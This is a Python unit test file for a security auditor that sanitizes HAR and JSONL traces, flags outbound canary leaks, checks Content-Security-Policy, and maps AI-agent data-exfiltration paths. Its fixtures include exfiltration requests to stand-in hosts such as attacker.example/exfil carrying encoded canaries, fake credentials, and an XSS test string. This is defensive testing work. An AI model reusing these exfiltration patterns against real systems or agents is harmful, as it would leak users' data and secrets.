import base64
import io
import json
import os
from pathlib import Path
import re
import tempfile
import time
import unittest
from unittest.mock import patch
import urllib.parse

from panthera_auditor.topology_mapper import CapabilityNode, TrustEdge, analyze_runtime_topology
from panthera_auditor.trace_sanitizer import (
    evaluate_csp_level3,
    main as cli_main,
    process_har_or_jsonl,
    redact_text,
    run_self_test,
)

UUID_RE = re.compile(
    r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[1-5][0-9a-fA-F]{3}-[89abAB][0-9a-fA-F]{3}-[0-9a-fA-F]{12}$"
)


class TestPantheraAuditor(unittest.TestCase):
    def test_three_pass_sanitizer_and_csp3(self) -> None:
        res = run_self_test()
        self.assertEqual(res["self_test"], "PASSED")
        self.assertIn("PA-DLP-001", res["detected_rules"])
        self.assertIn("PA-SANDBOX-001", res["detected_rules"])

    def test_lethal_trifecta_topology_detection(self) -> None:
        nodes = [
            CapabilityNode("ext_doc", "UNTRUSTED_SOURCE", "[OBSERVED]"),
            CapabilityNode("shared_ctx", "AGENT_CONTEXT", "[INFERRED]"),
            CapabilityNode("mail_vault", "PRIVILEGED_VAULT", "[OBSERVED]"),
            CapabilityNode("img_fetch", "EGRESS_SINK", "[OPAQUE]"),
        ]
        edges = [
            TrustEdge("ext_doc", "shared_ctx", inhibited=False),
            TrustEdge("mail_vault", "shared_ctx", inhibited=False),
            TrustEdge("shared_ctx", "img_fetch", inhibited=False),
        ]
        topo = analyze_runtime_topology(nodes, edges)
        self.assertTrue(topo["lethal_trifecta_detected"])
        self.assertIn("img_fetch", topo["exposed_egress_sinks"])
        self.assertEqual(topo["unmarked_opaque_zones"], ["img_fetch"])
        self.assertTrue(len(topo["witness_paths"]) == 1)
        self.assertEqual(topo["witness_paths"][0]["coalescence_node"], "shared_ctx")

    def test_b64_path_alignment_urlsafe_and_nested_encodings(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            c1 = "CANARY_DEF_Z2_11223344"
            c2 = "CANARY_DEF_Z2_55667788"
            c3 = "CANARY_CORP_Z3_AABBCCDD"
            c4 = "CANARY_DEF_Z4_DEADBEEF"
            # Path-embedded Base64 with 7-char /exfil/ prefix (previously phase-shifted!)
            b64_path = base64.b64encode(f"q={c1}".encode("utf-8")).decode("ascii")
            # URL-safe Base64 containing '-' or '_' characters
            b64_urlsafe = base64.urlsafe_b64encode(b"\xfb\xef\xbf" + c2.encode("utf-8")).decode("ascii")
            # Percent-encoded standard Base64 with '+' and '/' and '='
            raw_b64_c3 = base64.b64encode(b"???" + c3.encode("utf-8")).decode("ascii")
            pct_b64_c3 = urllib.parse.quote(raw_b64_c3, safe="")
            # Base64 wrapping URL-encoded canary + JSON unicode escape in POST body
            b64_urlenc = base64.b64encode(urllib.parse.quote(c4).encode("ascii")).decode("ascii")
            uni_canary = "\\u0043ANARY_DEF_Z1_CAFEBABE"

            har = {
                "log": {
                    "entries": [
                        {
                            "request": {
                                "url": f"https://attacker.example/exfil/{b64_path}",
                                "headers": [{"name": "X-Custom", "value": f"prefix_{b64_urlsafe}"}],
                                "queryString": [{"name": "p", "value": f"https://attacker.example/exfil/{b64_path}"}],
                                "postData": {
                                    "text": json.dumps({"nested": b64_urlenc, "uni": uni_canary}),
                                    "params": [{"name": "field", "value": pct_b64_c3}],
                                },
                            },
                            "response": {
                                "headers": [],
                                "content": {"text": "CANARY_DEF_Z2_99999999"},
                            },
                        }
                    ]
                }
            }
            har_p = tmp_p / "nested.har"
            san_p = tmp_p / "nested.sanitized.har"
            sarif_p = tmp_p / "nested.sarif"
            har_p.write_text(json.dumps(har), encoding="utf-8")

            res = process_har_or_jsonl(har_p, san_p, sarif_p)
            dlp_msgs = [r["message"]["text"] for r in res["findings"] if r["ruleId"] == "PA-DLP-001"]
            joined = "\n".join(dlp_msgs)
            self.assertIn(c1, joined)
            self.assertIn(c2, joined)
            self.assertIn(c3, joined)
            self.assertIn(c4, joined)
            self.assertIn("CANARY_DEF_Z1_CAFEBABE", joined)
            # Inbound response canary must NOT be flagged
            self.assertNotIn("CANARY_DEF_Z2_99999999", joined)
            # Exact deduplication: 5 unique outbound canaries -> 5 PA-DLP-001 findings
            self.assertEqual(len(dlp_msgs), 5)

    def test_har_deduplication_and_exact_line_anchoring(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            b64_c = base64.b64encode(b"q=CANARY_DEF_Z2_A1B2C3D4").decode("ascii")
            har = {
                "log": {
                    "entries": [
                        {
                            "request": {
                                "url": "https://benign.example/page?x=1%202",
                                "headers": [],
                                "queryString": [{"name": "x", "value": "1 2"}],
                            },
                            "response": {"headers": [], "content": {"text": "ok"}},
                        },
                        {
                            "request": {
                                "url": f"https://leak.example/api?payload={b64_c}&space=%20",
                                "headers": [],
                                "queryString": [
                                    {"name": "payload", "value": b64_c},
                                    {"name": "space", "value": " "},
                                ],
                                "postData": None,
                            },
                            "response": {"headers": [], "content": None},
                        },
                    ]
                }
            }
            har_p = tmp_p / "multi.har"
            san_p = tmp_p / "multi.sanitized.har"
            sarif_p = tmp_p / "multi.sarif"
            har_p.write_text(json.dumps(har), encoding="utf-8")

            res = process_har_or_jsonl(har_p, san_p, sarif_p)
            dlp = [r for r in res["findings"] if r["ruleId"] == "PA-DLP-001"]
            self.assertEqual(len(dlp), 1)
            anchored_line = dlp[0]["locations"][0]["physicalLocation"]["region"]["startLine"]
            san_lines = san_p.read_text(encoding="utf-8").splitlines()
            # Must anchor inside entry 2 on the actual encoded payload line, NOT line 1
            self.assertGreater(anchored_line, 10)
            self.assertIn(b64_c, san_lines[anchored_line - 1])

    def test_credential_sanitization_har_and_b64_body(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            jwt_tok = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2VyMTIzNDUifQ.signature_payload_abc123"
            gkey = "AIza" + "B" * 35
            b64_resp = base64.b64encode(
                json.dumps({"token": jwt_tok, "api_key": "secret_body_key_987654"}).encode("utf-8")
            ).decode("ascii")
            har = {
                "log": {
                    "entries": [
                        {
                            "request": {
                                "url": f"https://alice:hunter2pass@api.example.com/v1?api_key={gkey}&auth=Bearer%20url_bearer_tok_12345#access_token=frag_tok_987654321",
                                "headers": [
                                    {"name": "X-Goog-Api-Key", "value": gkey},
                                    {"name": "X-Custom", "value": f"Basic dXNlcjpzZWNyZXRwYXNz"},
                                ],
                                "cookies": [{"name": "SID", "value": "sid_secret"}],
                                "queryString": [{"name": "api_key", "value": gkey}],
                                "postData": {
                                    "text": json.dumps({"client_secret": "post_secret_12345678"}),
                                    "params": [{"name": "refresh_token", "value": "rt_secret_abcdef123"}],
                                },
                            },
                            "response": {
                                "headers": [{"name": "Set-Cookie", "value": "SID=resp_secret"}],
                                "cookies": [{"name": "SID", "value": "resp_secret"}],
                                "redirectURL": "https://app.example.com/cb#id_token=redir_secret_987654",
                                "content": {"encoding": "base64", "text": b64_resp},
                            },
                            "_webSocketMessages": [
                                {"type": "send", "data": f"auth {jwt_tok} CANARY_DEF_Z2_FACEFEED"},
                                {"type": "receive", "data": "CANARY_DEF_Z2_11111111 Bearer ws_recv_tok_99999"},
                            ],
                        }
                    ]
                }
            }
            har_p = tmp_p / "creds.har"
            san_p = tmp_p / "creds.sanitized.har"
            sarif_p = tmp_p / "creds.sarif"
            har_p.write_text(json.dumps(har), encoding="utf-8")

            res = process_har_or_jsonl(har_p, san_p, sarif_p)
            san_txt = san_p.read_text(encoding="utf-8")
            # Every credential must be gone from sanitized HAR
            for secret in (
                "hunter2pass",
                gkey,
                "url_bearer_tok_12345",
                "frag_tok_987654321",
                "dXNlcjpzZWNyZXRwYXNz",
                "sid_secret",
                "post_secret_12345678",
                "rt_secret_abcdef123",
                "resp_secret",
                "redir_secret_987654",
                jwt_tok,
                "ws_recv_tok_99999",
            ):
                self.assertNotIn(secret, san_txt)
            # Base64 response body must be decoded, redacted, and re-encoded
            san_doc = json.loads(san_txt)
            redacted_resp = base64.b64decode(san_doc["log"]["entries"][0]["response"]["content"]["text"]).decode("utf-8")
            self.assertNotIn(jwt_tok, redacted_resp)
            self.assertNotIn("secret_body_key_987654", redacted_resp)
            self.assertIn("[REDACTED_SECRET]", redacted_resp)
            # PostData JSON remains valid JSON after key-value redaction
            post_obj = json.loads(san_doc["log"]["entries"][0]["request"]["postData"]["text"])
            self.assertEqual(post_obj["client_secret"], "[REDACTED_SECRET]")
            # SARIF target must strip userinfo (alice:hunter2pass@)
            sarif_txt = sarif_p.read_text(encoding="utf-8")
            self.assertNotIn("hunter2pass", sarif_txt)
            self.assertNotIn("alice:", sarif_txt)
            # Outbound WS send detected, inbound WS receive excluded
            dlp_msgs = [r["message"]["text"] for r in res["findings"] if r["ruleId"] == "PA-DLP-001"]
            self.assertEqual(len(dlp_msgs), 1)
            self.assertIn("CANARY_DEF_Z2_FACEFEED", dlp_msgs[0])
            # Idempotence of redact_text
            sample = '{"api_key": "my_secret_value_123456", "ok": true}'
            once = redact_text(sample)
            self.assertEqual(once, redact_text(once))
            self.assertEqual(json.loads(once)["api_key"], "[REDACTED_SECRET]")

    def test_csp_level3_meta_quotes_multi_policy_and_sandbox(self) -> None:
        # Subdomain wildcard is NOT arbitrary third-party egress; uppercase HTTPS:/WSS: ARE
        safe_issues = evaluate_csp_level3(
            "default-src 'none'; connect-src https://*.trusted.example.com; img-src 'self' data:; media-src 'none'; form-action https://*.trusted.example.com"
        )
        self.assertEqual(safe_issues, [])

        bypass_issues = evaluate_csp_level3(
            "default-src 'none'; connect-src WSS:; img-src HTTPS://*; media-src 'none'; form-action HTTP:"
        )
        bypass_rules = [i["rule_id"] for i in bypass_issues]
        self.assertEqual(bypass_rules.count("PA-CSP-003"), 2)
        self.assertIn("PA-CSP-004", bypass_rules)

        # Multi-policy intersection: CDN header + strict app header -> safe
        intersect_issues = evaluate_csp_level3([
            "frame-ancestors 'self'",
            "default-src 'none'; form-action 'none'",
        ])
        self.assertEqual(intersect_issues, [])

        # CSP header sandbox directive escape
        csp_sb_issues = evaluate_csp_level3("default-src 'none'; form-action 'none'; sandbox allow-scripts allow-same-origin")
        self.assertEqual([i["rule_id"] for i in csp_sb_issues], ["PA-SANDBOX-001"])

        # HTML <meta> with reversed attribute order, single quotes inside double quotes, HTML comment, and 2nd unsafe iframe
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            html_body = (
                "<!-- <iframe sandbox=\"allow-scripts allow-same-origin\"></iframe> -->"
                "<meta content=\"default-src 'none'; form-action 'none'; sandbox allow-scripts allow-same-origin\" "
                "http-equiv=\"Content-Security-Policy\">"
                "<iframe sandbox=\"allow-scripts\"></iframe>"
                "<iframe sandbox=\"allow-scripts allow-same-origin\"></iframe>"
            )
            har = {
                "log": {
                    "entries": [
                        {
                            "request": {"url": "https://app.example.com/Preview/doc1", "headers": []},
                            "response": {
                                "headers": [
                                    {"name": "Content-Security-Policy-Report-Only", "value": "default-src *"}
                                ],
                                "content": {"text": html_body},
                            },
                        }
                    ]
                }
            }
            har_p = tmp_p / "csp.har"
            san_p = tmp_p / "csp.sanitized.har"
            har_p.write_text(json.dumps(har), encoding="utf-8")
            res = process_har_or_jsonl(har_p, san_p)
            rule_ids = [r["ruleId"] for r in res["findings"]]
            # Enforced <meta> CSP satisfies CSP (so no PA-CSP-001/002/003/004), but 2nd iframe triggers PA-SANDBOX-001
            self.assertEqual(rule_ids, ["PA-SANDBOX-001"])

            # <meta> containing ONLY ignored directives (frame-ancestors) does NOT count as enforced CSP
            har_ignored = {
                "log": {
                    "entries": [
                        {
                            "request": {"url": "https://app.example.com/preview/doc2", "headers": []},
                            "response": {
                                "headers": [
                                    {"name": "Content-Security-Policy-Report-Only", "value": "default-src *"}
                                ],
                                "content": {
                                    "text": '<meta http-equiv="Content-Security-Policy" content="frame-ancestors \'none\'">'
                                },
                            },
                        }
                    ]
                }
            }
            har_p2 = tmp_p / "csp_ignored.har"
            san_p2 = tmp_p / "csp_ignored.sanitized.har"
            har_p2.write_text(json.dumps(har_ignored), encoding="utf-8")
            res2 = process_har_or_jsonl(har_p2, san_p2)
            rule_ids2 = {r["ruleId"] for r in res2["findings"]}
            self.assertIn("PA-CSP-001", rule_ids2)
            self.assertIn("PA-CSP-002", rule_ids2)

    def test_jsonl_mcp_sanitization_and_sarif_baseline_lifecycle(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            run1_in = tmp_p / "trace1.jsonl"
            run1_san = tmp_p / "trace1.sanitized.jsonl"
            run1_sarif = tmp_p / "run1.sarif"

            lines_r1 = [
                json.dumps({"direction": "inbound", "type": "tool_result", "payload": "CANARY_DEF_Z2_00001111"}),
                json.dumps({
                    "type": "tool_call",
                    "method": "tools/call",
                    "params": {"name": "web_fetch", "arguments": {"q": "CANARY_DEF_Z2_11112222", "api_key": "sk_secret_1234567890"}},
                }),
                json.dumps({
                    "type": "request",
                    "url": "https://u:pw@exfil.example/hit?d=CANARY_DEF_Z3_33334444&access_token=tok_secret_99999",
                    "headers": [{"name": "Authorization", "value": "Bearer header_secret_55555"}],
                }),
                "MALFORMED_LINE Bearer raw_line_secret_77777",
            ]
            run1_in.write_text("\n".join(lines_r1) + "\n", encoding="utf-8")
            res1 = process_har_or_jsonl(run1_in, run1_san, run1_sarif)
            self.assertEqual(res1["findings_count"], 2)
            self.assertEqual(res1["baseline_summary"], {"new": 2, "unchanged": 0, "absent": 0})
            # Check exact line numbers (line 2 and line 3)
            line_nos = [f["locations"][0]["physicalLocation"]["region"]["startLine"] for f in res1["findings"]]
            self.assertEqual(line_nos, [2, 3])
            # Check sanitized JSONL lines 1-3 remain valid JSON and redact all secrets
            san_lines = run1_san.read_text(encoding="utf-8").splitlines()
            for idx in range(3):
                json.loads(san_lines[idx])
            san_all = "\n".join(san_lines)
            for sec in ("sk_secret_1234567890", "tok_secret_99999", "header_secret_55555", "raw_line_secret_77777", "pw@"):
                self.assertNotIn(sec, san_all)

            sarif1_doc = json.loads(run1_sarif.read_text(encoding="utf-8"))
            run1_guid = sarif1_doc["runs"][0]["automationDetails"]["guid"]
            self.assertRegex(run1_guid, UUID_RE)
            self.assertNotIn("baselineGuid", sarif1_doc["runs"][0])
            # Static rule descriptions must not leak specific canary tokens
            for rule in sarif1_doc["runs"][0]["tool"]["driver"]["rules"]:
                self.assertNotIn("CANARY_DEF_", rule["shortDescription"]["text"])

            # Run 2: rotate canary hex on web_fetch (unchanged!), resolve exfil.example (absent!)
            run2_in = tmp_p / "trace2.jsonl"
            run2_san = tmp_p / "trace2.sanitized.jsonl"
            run2_sarif = tmp_p / "run2.sarif"
            run2_in.write_text(
                json.dumps({
                    "type": "tool_call",
                    "method": "tools/call",
                    "params": {"name": "web_fetch", "arguments": {"q": "CANARY_DEF_Z2_AABBCCDD"}},
                }) + "\n",
                encoding="utf-8",
            )
            res2 = process_har_or_jsonl(run2_in, run2_san, run2_sarif, previous_sarif=run1_sarif)
            self.assertEqual(res2["findings_count"], 1)
            self.assertEqual(res2["findings"][0]["baselineState"], "unchanged")
            self.assertEqual(res2["baseline_summary"], {"new": 0, "unchanged": 1, "absent": 1})

            sarif2_doc = json.loads(run2_sarif.read_text(encoding="utf-8"))
            self.assertEqual(sarif2_doc["runs"][0]["baselineGuid"], run1_guid)
            states = {r["baselineState"] for r in sarif2_doc["runs"][0]["results"]}
            self.assertEqual(states, {"unchanged", "absent"})

            # Empty baseline runs: [] does not crash
            empty_base = tmp_p / "empty_base.sarif"
            empty_base.write_text(json.dumps({"version": "2.1.0", "runs": []}), encoding="utf-8")
            res3 = process_har_or_jsonl(run2_in, run2_san, tmp_p / "run3.sarif", previous_sarif=empty_base)
            self.assertEqual(res3["findings_count"], 1)

    def test_topology_dangling_intermediate_coalescence_actuator_and_mermaid(self) -> None:
        # Shared intermediate tool_bus coalescence + MUTATING_ACTUATOR + dangling edge + unsafe Mermaid chars
        nodes = [
            CapabilityNode("ext_doc", "UNTRUSTED_SOURCE", "[OBSERVED]"),
            CapabilityNode("ctx_1", "AGENT_CONTEXT", "[INFERRED]"),
            CapabilityNode("mail_vault", "PRIVILEGED_VAULT", "[OBSERVED]"),
            CapabilityNode("tool_bus", "TOOL_ROUTER", "[INFERRED]"),
            CapabilityNode("end", "MUTATING_ACTUATOR", "[OPAQUE]"),
        ]
        edges = [
            TrustEdge("ext_doc", "ctx_1", inhibited=False),
            TrustEdge("ctx_1", "tool_bus", inhibited=False, control_note='DLP | "Check"'),
            TrustEdge("mail_vault", "tool_bus", inhibited=False),
            TrustEdge("tool_bus", "end", inhibited=True, control_note="Blocked lane"),
            TrustEdge("tool_bus", "end", inhibited=False, control_note="Bypass lane"),
            TrustEdge("ctx_1", "missing_node", inhibited=False),
        ]
        topo = analyze_runtime_topology(nodes, edges)
        self.assertTrue(topo["lethal_trifecta_detected"])
        self.assertEqual(topo["exposed_egress_sinks"], [])
        self.assertEqual(topo["exposed_mutating_actuators"], ["end"])
        self.assertIn("tool_bus", topo["coalesced_nodes"])
        self.assertEqual(topo["dangling_edge_targets"], ["missing_node"])
        self.assertIn("node_end[", topo["mermaid_diagram"])
        self.assertIn("&#124;", topo["mermaid_diagram"])
        self.assertIn("&quot;", topo["mermaid_diagram"])

        # Isolated paths (no shared agent/bus coalescence) must NOT trigger false positive
        iso_nodes = [
            CapabilityNode("ext_doc", "UNTRUSTED_SOURCE", "[OBSERVED]"),
            CapabilityNode("ctx_1", "AGENT_CONTEXT", "[INFERRED]"),
            CapabilityNode("mail_vault", "PRIVILEGED_VAULT", "[OBSERVED]"),
            CapabilityNode("img_fetch", "EGRESS_SINK", "[OBSERVED]"),
        ]
        iso_edges = [
            TrustEdge("ext_doc", "ctx_1", inhibited=False),
            TrustEdge("ctx_1", "img_fetch", inhibited=False),
            TrustEdge("mail_vault", "img_fetch", inhibited=False),
        ]
        iso_topo = analyze_runtime_topology(iso_nodes, iso_edges)
        self.assertFalse(iso_topo["lethal_trifecta_detected"])

    def test_topology_linear_scaling_200_nodes(self) -> None:
        # Verifies O(V+E) reverse-BFS fix handles large graphs instantaneously
        nodes = [CapabilityNode("src_0", "UNTRUSTED_SOURCE", "[OBSERVED]")]
        edges = []
        for i in range(100):
            nodes.append(CapabilityNode(f"ctx_{i}", "AGENT_CONTEXT", "[INFERRED]"))
            edges.append(TrustEdge("src_0" if i == 0 else f"ctx_{i-1}", f"ctx_{i}", inhibited=False))
        for j in range(50):
            nodes.append(CapabilityNode(f"vault_{j}", "PRIVILEGED_VAULT", "[OBSERVED]"))
            edges.append(TrustEdge(f"ctx_{j}", f"vault_{j}", inhibited=False))
        nodes.append(CapabilityNode("sink_0", "EGRESS_SINK", "[OPAQUE]"))
        edges.append(TrustEdge("ctx_99", "sink_0", inhibited=False))
        topo = analyze_runtime_topology(nodes, edges)
        self.assertTrue(topo["lethal_trifecta_detected"])
        self.assertEqual(topo["exposed_egress_sinks"], ["sink_0"])

    def test_pass2_special_char_secrets_pem_url_headers_and_har_metadata(self) -> None:
        pem_hdr = "-----BEGIN " + "PRIVATE KEY-----"
        pem_ftr = "-----END " + "PRIVATE KEY-----"
        pem_key = f"{pem_hdr}\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcw\n{pem_ftr}"
        proj_tok = "sk" + "-proj-" + "AbCdEfGhIjKlMnOpQrStUvWx"
        page_oauth = "ya29" + ".page_secret_token_99999"
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            # Unpadded base64 HTML+secret response body
            raw_html = (
                '<meta http-equiv="Content-Security-Policy" content="default-src \'none\'; form-action \'none\'">'
                + '{"password": "P@ss\'w0rd!#123", "token": "'
                + proj_tok
                + '"}'
            )
            unpadded_b64 = base64.b64encode(raw_html.encode("utf-8")).decode("ascii").rstrip("=")
            har = {
                "log": {
                    "pages": [
                        {"id": "p1", "title": f"https://app.example/cb?access_token={page_oauth}"}
                    ],
                    "entries": [
                        {
                            "_initiator": {"url": "https://bob:initpass@cdn.example/app.js?api_key=init_key_123456"},
                            "comment": f"debug {pem_key}",
                            "request": {
                                "url": " //alice:proto_pass@leak.example/hit?q=CANARY_DEF_Z2_BEEF1234",
                                "headers": [
                                    {"name": "Referer", "value": "https://alice:refpass@app.example/p?password=short&auth=Bearer%20ref_tok_12345"}
                                ],
                                "cookies": [],
                                "queryString": [],
                            },
                            "response": {
                                "headers": [
                                    {"name": "Location", "value": "https://alice:locpass@app.example/done#id_token=loc_secret_98765"}
                                ],
                                "cookies": [],
                                "content": {"encoding": "base64", "text": unpadded_b64},
                            },
                        }
                    ],
                }
            }
            har_p = tmp_p / "meta.har"
            san_p = tmp_p / "meta.sanitized.har"
            sarif_p = tmp_p / "meta.sarif"
            har_p.write_text(json.dumps(har), encoding="utf-8")

            res = process_har_or_jsonl(har_p, san_p, sarif_p)
            san_txt = san_p.read_text(encoding="utf-8")
            sarif_txt = sarif_p.read_text(encoding="utf-8")
            for secret in (
                page_oauth,
                "initpass",
                "init_key_123456",
                "MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcw",
                "proto_pass",
                "refpass",
                "ref_tok_12345",
                "locpass",
                "loc_secret_98765",
            ):
                self.assertNotIn(secret, san_txt)
                self.assertNotIn(secret, sarif_txt)
            # Decoded unpadded b64 response must have redacted special-char password & project token
            san_doc = json.loads(san_txt)
            dec_resp = base64.b64decode(san_doc["log"]["entries"][0]["response"]["content"]["text"]).decode("utf-8")
            self.assertNotIn("P@ss'w0rd!#123", dec_resp)
            self.assertNotIn(proj_tok, dec_resp)
            # Enforced CSP from unpadded b64 <meta> succeeded -> only PA-DLP-001 finding
            self.assertEqual([r["ruleId"] for r in res["findings"]], ["PA-DLP-001"])
            # Leading-whitespace + protocol-relative target stripped cleanly without userinfo
            self.assertIn("//leak.example/hit", res["findings"][0]["message"]["text"])
            # Quoted special-char redaction preserves valid JSON & idempotence
            pw_json = '{"password": "P@ss\'w0rd!#123", "empty": ""}'
            red_once = redact_text(pw_json)
            self.assertEqual(json.loads(red_once)["password"], "[REDACTED_SECRET]")
            self.assertEqual(red_once, redact_text(red_once))

    def test_pass2_raw_mcp_jsonrpc_and_empty_jsonl(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            trace_p = tmp_p / "mcp.jsonl"
            san_p = tmp_p / "mcp.sanitized.jsonl"
            sarif_p = tmp_p / "mcp.sarif"
            lines = [
                json.dumps({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "tools/call",
                    "params": {"name": "search_web", "arguments": {"query": "CANARY_DEF_Z2_1234ABCD"}},
                }),
                json.dumps({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "result": {"content": [{"type": "text", "text": "CANARY_DEF_Z1_9999AAAA"}]},
                }),
            ]
            trace_p.write_text("\n".join(lines) + "\n", encoding="utf-8")
            res = process_har_or_jsonl(trace_p, san_p, sarif_p)
            self.assertEqual(res["findings_count"], 1)
            self.assertIn("CANARY_DEF_Z2_1234ABCD", res["findings"][0]["message"]["text"])
            self.assertIn("search_web", res["findings"][0]["message"]["text"])

            # Empty JSONL trace succeeds cleanly with 0 findings
            empty_in = tmp_p / "empty.jsonl"
            empty_san = tmp_p / "empty.sanitized.jsonl"
            empty_sarif = tmp_p / "empty.sarif"
            empty_in.write_text("\n  \n", encoding="utf-8")
            empty_res = process_har_or_jsonl(empty_in, empty_san, empty_sarif)
            self.assertEqual(empty_res["findings_count"], 0)
            self.assertEqual(empty_san.read_text(encoding="utf-8"), "")

    def test_pass2_atomic_io_symlink_rejection_and_cli_flags(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            in_p = tmp_p / "trace.jsonl"
            in_p.write_text(
                json.dumps({"type": "tool_call", "tool": "fetch", "arguments": {"q": "CANARY_DEF_Z2_AABB1122"}}) + "\n",
                encoding="utf-8",
            )
            victim = tmp_p / "victim.txt"
            victim.write_text("DO_NOT_OVERWRITE", encoding="utf-8")
            sym_out = tmp_p / "sym_out.jsonl"
            os.symlink(victim, sym_out)

            # Fail-closed on symlink destination
            with self.assertRaises(ValueError):
                process_har_or_jsonl(in_p, sym_out)
            self.assertEqual(victim.read_text(encoding="utf-8"), "DO_NOT_OVERWRITE")

            # Fail-closed on directory destination
            dir_out = tmp_p / "outdir"
            dir_out.mkdir()
            with self.assertRaises(IsADirectoryError):
                process_har_or_jsonl(in_p, dir_out)

            # CLI flags: --fail-on-findings returns exit 2 when findings exist, 0 when clean
            out_p = tmp_p / "cli.sanitized.jsonl"
            sarif_p = tmp_p / "cli.sarif"
            buf = io.StringIO()
            with patch("sys.stdout", buf):
                rc = cli_main(["--input", str(in_p), "--out", str(out_p), "--sarif", str(sarif_p), "--fail-on-findings"])
            self.assertEqual(rc, 2)
            # Zero leftover .tmp files after atomic replace
            self.assertEqual(list(tmp_p.glob("*.tmp")), [])

            # Missing input returns fail-closed exit code 1 with JSON stderr
            err_buf = io.StringIO()
            with patch("sys.stderr", err_buf):
                rc_err = cli_main(["--input", str(tmp_p / "nonexistent.har")])
            self.assertEqual(rc_err, 1)
            self.assertIn("error", json.loads(err_buf.getvalue()))

    def test_pass2_csp_first_directive_wins_and_large_b64_hot_path(self) -> None:
        # First-directive-wins within a single CSP policy
        self.assertEqual(
            evaluate_csp_level3("default-src 'none'; default-src *; form-action 'none'", iframe_sandbox=""),
            [],
        )
        permissive_first = evaluate_csp_level3("default-src *; default-src 'none'; form-action 'none'")
        self.assertEqual(len(permissive_first), 3)

        # Large 2 MB Base64 POST body with /exfil/ prefix completes quickly without O(N) slicing blowup
        with tempfile.TemporaryDirectory() as tmp:
            tmp_p = Path(tmp)
            payload_bytes = (b"A" * 1_500_000) + b"CANARY_DEF_Z2_99887766"
            large_b64 = base64.b64encode(payload_bytes).decode("ascii")
            har = {
                "log": {
                    "entries": [
                        {
                            "request": {
                                "url": "https://upload.example/v1/bin",
                                "headers": [],
                                "postData": {"text": f"/exfil/{large_b64}"},
                            },
                            "response": {"headers": [], "content": {"text": "ok"}},
                        }
                    ]
                }
            }
            har_p = tmp_p / "large.har"
            san_p = tmp_p / "large.sanitized.har"
            har_p.write_text(json.dumps(har), encoding="utf-8")
            t0 = time.monotonic()
            res = process_har_or_jsonl(har_p, san_p)
            elapsed = time.monotonic() - t0
            self.assertEqual(res["findings_count"], 1)
            self.assertIn("CANARY_DEF_Z2_99887766", res["findings"][0]["message"]["text"])
            self.assertLess(elapsed, 5.0)

    def test_pass2_topology_bool_inhibited_cycles_empty_and_html_escaping(self) -> None:
        # Non-bool inhibited (e.g. "false" string) must fail closed with TypeError
        with self.assertRaises(TypeError):
            TrustEdge("a", "b", inhibited="false")  # type: ignore[arg-type]

        # Empty topology
        empty = analyze_runtime_topology([], [])
        self.assertFalse(empty["lethal_trifecta_detected"])
        self.assertEqual(empty["mermaid_diagram"], "flowchart LR")

        # Cycles, duplicate node IDs, and HTML tag escaping in Mermaid
        nodes = [
            CapabilityNode("src", "UNTRUSTED_SOURCE", "[OBSERVED]"),
            CapabilityNode("ctx", "AGENT_CONTEXT", "[INFERRED]"),
            CapabilityNode("ctx", "AGENT_CONTEXT", "[INFERRED]"),
            CapabilityNode("vault", "PRIVILEGED_VAULT", "[OBSERVED]"),
            CapabilityNode("sink", "EGRESS_SINK", "[OPAQUE]"),
        ]
        edges = [
            TrustEdge("src", "ctx", inhibited=False, control_note="<script>alert(1)</script>"),
            TrustEdge("ctx", "ctx", inhibited=False),
            TrustEdge("ctx", "src", inhibited=False),
            TrustEdge("ctx", "vault", inhibited=False),
            TrustEdge("ctx", "sink", inhibited=False),
        ]
        topo = analyze_runtime_topology(nodes, edges)
        self.assertTrue(topo["lethal_trifecta_detected"])
        self.assertEqual(topo["exposed_egress_sinks"], ["sink"])
        self.assertNotIn("<script>", topo["mermaid_diagram"])
        self.assertIn("&lt;script&gt;", topo["mermaid_diagram"])
        self.assertEqual(topo["mermaid_diagram"].count('  ctx["'), 1)


if __name__ == "__main__":
    unittest.main()
